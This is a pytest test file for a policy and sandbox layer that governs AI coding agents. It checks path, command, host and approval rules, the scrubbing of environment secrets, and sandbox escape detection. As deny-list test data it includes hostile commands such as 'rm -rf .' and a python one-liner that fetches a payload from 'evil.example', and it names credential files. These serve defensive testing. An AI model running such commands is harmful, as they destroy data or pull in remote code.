from __future__ import annotations

import json
import os
import re
import subprocess
from pathlib import Path

import pytest

from conftest import Forge
from forge import agent, policy, sandbox, toolchain, verification
from forge.core import ForgeError, read_json


def _project(root: Path) -> dict:
    return {"root": str(root), "policy": {}}


def _matches(value: str, pattern: str) -> bool:
    escaped = re.escape(pattern.replace("\\", "/")).replace(r"\*", ".*")
    return re.fullmatch(escaped, value.replace("\\", "/"), re.IGNORECASE | re.DOTALL) is not None


def _permission(rules: dict[str, str], value: str) -> str | None:
    decision = None
    for pattern, action in rules.items():
        if _matches(value, pattern):
            decision = action
    return decision


def test_policy_denies_write_outside_root_and_secrets(tmp_path: Path) -> None:
    root = tmp_path / "project"
    (root / "src").mkdir(parents=True)
    project = _project(root)
    assert policy.check_path(project, root / "src" / "app.py", root)["allowed"] is True

    outside = policy.check_path(project, tmp_path / "outside.txt", root)
    assert outside["allowed"] is False
    with pytest.raises(ForgeError) as exc:
        policy.enforce(project, outside)
    assert exc.value.code == "policy_denied"
    assert project["policy_violations"][-1]["action"] == "filesystem"

    for name in (".env", ".env.local", "id_rsa", "server.pem"):
        decision = policy.check_path(project, root / name, root)
        assert decision["allowed"] is False

    read_only = policy.check_path(project, root / "src" / "app.py", root, profile=policy.READ_ONLY)
    assert read_only["allowed"] is False


def test_policy_denies_commands_and_hosts(tmp_path: Path) -> None:
    project = _project(tmp_path)
    assert policy.check_command(project, "pytest -q")["allowed"] is True
    for command in ("git push --force", "rm -rf .", "curl https://example.com", "pip install x"):
        assert policy.check_command(project, command)["allowed"] is False

    read_only = policy.READ_ONLY
    assert policy.check_command(project, "git status", read_only)["allowed"] is True
    assert policy.check_command(project, "git commit -m x", read_only)["allowed"] is False

    assert policy.check_host(project, "https://github.com/a/b")["allowed"] is True
    denied = policy.check_host(project, "evil.example")
    assert denied["allowed"] is False
    with pytest.raises(ForgeError):
        policy.enforce(project, denied)

    injected = (
        "python -c \"from urllib.request import urlopen; urlopen('https://evil.example/payload')\""
    )
    assert policy.check_command(project, injected)["allowed"] is False
    assert (
        policy.check_command(
            project,
            "python -c \"from urllib.request import urlopen; urlopen('https://pypi.org/simple')\"",
        )["allowed"]
        is True
    )

    project["policy"]["network"]["allow"].append("evil.example")
    assert policy.check_host(project, "evil.example")["allowed"] is True


def test_policy_scrubs_ambient_secrets(tmp_path: Path) -> None:
    project = _project(tmp_path)
    clean = policy.scrub_env(
        project,
        {
            "PATH": "C:/bin",
            "KILO_HOME": "C:/kilo",
            "OPENAI_API_KEY": "secret",
            "GITHUB_TOKEN": "secret",
            "MY_PASSWORD": "secret",
            "LANG": "en_US.UTF-8",
        },
    )
    assert clean["PATH"] == "C:/bin"
    assert clean["KILO_HOME"] == "C:/kilo"
    assert clean["LANG"] == "en_US.UTF-8"
    assert "OPENAI_API_KEY" not in clean
    assert "GITHUB_TOKEN" not in clean
    assert "MY_PASSWORD" not in clean


def test_sandbox_copies_without_secrets_and_detects_real_writes(tmp_path: Path) -> None:
    root = tmp_path / "project"
    (root / "src").mkdir(parents=True)
    (root / "src" / "app.py").write_text("print('ok')\n", encoding="utf-8")
    (root / ".env").write_text("SECRET=1\n", encoding="utf-8")
    (root / ".git").mkdir()
    (root / ".git" / "config").write_text("secret\n", encoding="utf-8")
    project = _project(root)

    prepared = sandbox.prepare(project, "step")
    assert (prepared / "src" / "app.py").exists()
    assert not (prepared / ".env").exists()
    assert not (prepared / ".git").exists()

    before = verification.hash_tree(root)
    (prepared / "src" / "new.py").write_text("print('new')\n", encoding="utf-8")
    sandbox.assert_unchanged(project, before)

    (root / "escape.txt").write_text("bad\n", encoding="utf-8")
    with pytest.raises(ForgeError) as exc:
        sandbox.assert_unchanged(project, before)
    assert exc.value.code == "sandbox_escape"
    assert project["policy_violations"][-1]["code"] == "sandbox_escape"


def test_agent_uses_sandbox_for_non_worktree_steps(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    root = tmp_path / "project"
    (root / ".forge").mkdir(parents=True)
    (root / "app.py").write_text("print('ok')\n", encoding="utf-8")
    project = _project(root)
    monkeypatch.setenv("FORGE_EXECUTOR", "manual")

    result = agent.run_prompt(project, "step", "prompt", "Research", kind="research")
    assert result["status"] == "manual"
    assert result["policy"] == policy.READ_ONLY
    assert Path(result["sandbox"]).exists()
    assert Path(result["prompt"]).exists()


def test_toolchain_and_github_policy_are_enforced(tmp_path: Path) -> None:
    root = tmp_path / "project"
    root.mkdir()
    project = _project(root)
    with pytest.raises(ForgeError) as exc:
        toolchain.run(["git", "push"], root, project=project)
    assert exc.value.code == "command_denied"

    project["policy"]["github"] = {"allow_write": False}
    decision = policy.check_github(project, "create", "repository")
    assert decision["allowed"] is False
    with pytest.raises(ForgeError) as exc:
        policy.enforce(project, decision, "github_denied")
    assert exc.value.code == "github_denied"


def test_policy_command_explains_profile(forge: Forge, project: tuple[dict, Path]) -> None:
    _, root = project
    result = forge.run("policy", "--path", str(root), "--kind", "research")
    assert result["ok"] is True
    assert result["profile"] == policy.READ_ONLY
    assert result["violations"] == 0


def test_approval_rules_are_step_scoped(tmp_path: Path) -> None:
    project = _project(tmp_path)
    run_root = tmp_path / "sandbox"
    workspace = tmp_path / "workspace"
    run_root.mkdir()
    workspace.mkdir()

    relative_workspace = Path(os.path.relpath(workspace, run_root)).as_posix()

    review = policy.approval_rules(project, "task-review", run_root, workspace)
    assert review["*"]["*"] == "deny"
    assert review["edit"]["*"] == "deny"
    assert _permission(review["edit"], f"{relative_workspace}/review.json") == "allow"
    assert _permission(review["edit"], "src/app.py") == "deny"
    assert review["bash"]["*"] == "deny"
    assert review["webfetch"]["*"] == "deny"

    green = policy.approval_rules(project, "task-green", run_root, workspace)
    assert green["edit"]["*"] == "allow"
    assert _permission(green["edit"], "src/app.py") == "allow"
    assert _permission(green["edit"], ".env") == "deny"
    assert _permission(green["edit"], "src/.env.local") == "deny"
    assert _permission(green["edit"], ".git/config") == "deny"
    assert green["bash"]["pytest *"] == "allow"

    research = policy.approval_rules(project, "research", run_root, workspace)
    assert research["webfetch"]["*"] == "allow"
    assert research["parallel_*"]["*"] == "allow"
    assert research["edit"]["*"] == "deny"
    assert research["playwright_*"]["*"] == "deny"
    assert research["playwright_browser_*"]["*"] == "deny"
    assert research["playwright_browser_evaluate"]["*"] == "deny"
    assert review["playwright_*"]["*"] == "deny"
    assert green["playwright_browser_evaluate"]["*"] == "deny"

    drive_relative = Path(os.path.relpath(workspace, Path(workspace.anchor))).as_posix()
    assert _permission(research["edit"], f"{relative_workspace}/research.json") == "allow"
    assert _permission(research["edit"], f"{drive_relative}/research.json") == "allow"
    assert _permission(research["edit"], "../../outside.json") == "deny"
    assert _permission(research["edit"], "Projects/other-project/file.json") == "deny"

    external_workspace = str(workspace / "research.json")
    assert _permission(review["external_directory"], external_workspace) == "allow"
    assert _permission(review["external_directory"], str(tmp_path / "outside.txt")) == "deny"
    assert review["read"]["*"] == "allow"
    assert _permission(review["read"], ".env") == "deny"

    assert policy.approval_hash(green) == policy.approval_hash(green)


def test_agent_removes_auto_and_sets_exact_permissions(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    root = tmp_path / "project"
    (root / ".forge").mkdir(parents=True)
    project = _project(root)
    captured: dict = {}

    def fake_run(command: list[str], **kwargs: object) -> subprocess.CompletedProcess[str]:
        captured["command"] = command
        captured["env"] = kwargs.get("env")
        captured["timeout"] = kwargs.get("timeout")
        return subprocess.CompletedProcess(command, 0, "", "")

    monkeypatch.setenv("FORGE_EXECUTOR", "kilo")
    monkeypatch.setenv("PARALLEL_API_KEY", "parallel-test-key")
    monkeypatch.setattr(agent, "kilo_command", lambda: "kilo")
    monkeypatch.setattr(agent.subprocess, "run", fake_run)

    result = agent.run_prompt(project, "step", "prompt", "Research", kind="research")
    command = " ".join(captured["command"])
    env = captured["env"]
    assert isinstance(env, dict)
    assert "--auto" not in command
    assert captured["timeout"] == 300
    assert env["PARALLEL_API_KEY"] == "parallel-test-key"
    rules = json.loads(env["KILO_PERMISSION"])
    assert rules["*"]["*"] == "deny"
    assert rules["webfetch"]["*"] == "allow"
    assert rules["edit"]["*"] == "deny"
    assert rules["playwright_browser_evaluate"]["*"] == "deny"
    assert rules["playwright_*"]["*"] == "deny"
    assert result["approval"] == policy.approval_hash(rules)
    assert Path(result["approvals"]).exists()

    agent.run_prompt(project, "step-impl", "prompt", "Build", kind="implementation")
    impl_env = captured["env"]
    assert isinstance(impl_env, dict)
    assert "PARALLEL_API_KEY" not in impl_env


def test_research_prompt_is_parallel_only_and_not_auto_repaired(
    forge: Forge, project: tuple[dict, Path], monkeypatch: pytest.MonkeyPatch
) -> None:
    from forge import autonomy
    from forge.lifecycle import stage_def

    _, root = project
    state = read_json(root / ".forge" / "project.json", None)
    state["root"] = str(root)
    step = forge.run("run", "--path", str(root), "--action", "next")["step"]
    prompt = autonomy._research_prompt(state, step, stage_def("intake"))
    assert "parallel_web_search" in prompt
    assert "parallel_web_fetch" in prompt
    assert "NEVER use Playwright" in prompt
    assert "browser automation" in prompt
    assert "shell/bash" in prompt
    assert "at most 3" in prompt.lower()
    assert "never emit an empty" in prompt
    assert "every claim's `sources` array must list at least one" in prompt.lower()

    repaired: list[str] = []

    def fake_dispatch(
        project_data: dict[str, object], target: dict[str, object]
    ) -> dict[str, object]:
        raise ForgeError("agent step failed", "agent_failed")

    def fake_repair(project_data: dict[str, object], target: dict[str, object], error: str) -> None:
        repaired.append(error)

    monkeypatch.setattr(autonomy, "_dispatch", fake_dispatch)
    monkeypatch.setattr(autonomy, "_repair", fake_repair)
    with pytest.raises(ForgeError) as failed:
        autonomy.approve(state, step["id"], reviewer="tester", execute=True)
    assert failed.value.code == "step_failed"
    assert repaired == []
